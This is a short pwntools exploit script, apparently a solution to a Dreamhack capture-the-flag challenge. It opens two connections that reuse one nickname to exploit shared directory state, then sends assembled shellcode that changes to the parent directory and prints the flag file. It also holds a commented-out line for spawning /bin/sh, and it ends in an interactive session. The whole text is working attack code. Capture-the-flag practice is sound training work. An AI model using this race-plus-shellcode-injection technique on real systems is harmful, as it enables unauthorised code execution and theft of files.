from pwn import *
context.arch = 'amd64'
HOST, PORT = 'host3.dreamhack.games', 10817

# Conn A: creates /tmp/ZZZZ and is kept alive deliberately — do NOT close/feed it further
a = remote(HOST, PORT)
a.sendlineafter(b'> ', b'ZZZZ')
a.recvuntil(b'> ')   # this is the "Give me Machine code" prompt — leave it hanging, don't answer

# Conn B: reuses the same nickname while A is still open
b = remote(HOST, PORT)
b.sendlineafter(b'> ', b'ZZZZ')
b.recvuntil(b'(y/n)', timeout=5)   # if this times out, A's dir isn't visible to B -> hypothesis wrong
b.sendlineafter(b'> ', b'n')

sh  = shellcraft.chdir('..')
# sh += shellcraft.execve('bin/sh', 0, 0)
sh += shellcraft.cat('flag')
b.sendlineafter(b'> ', asm(sh))
b.sendline(b'id')

b.interactive()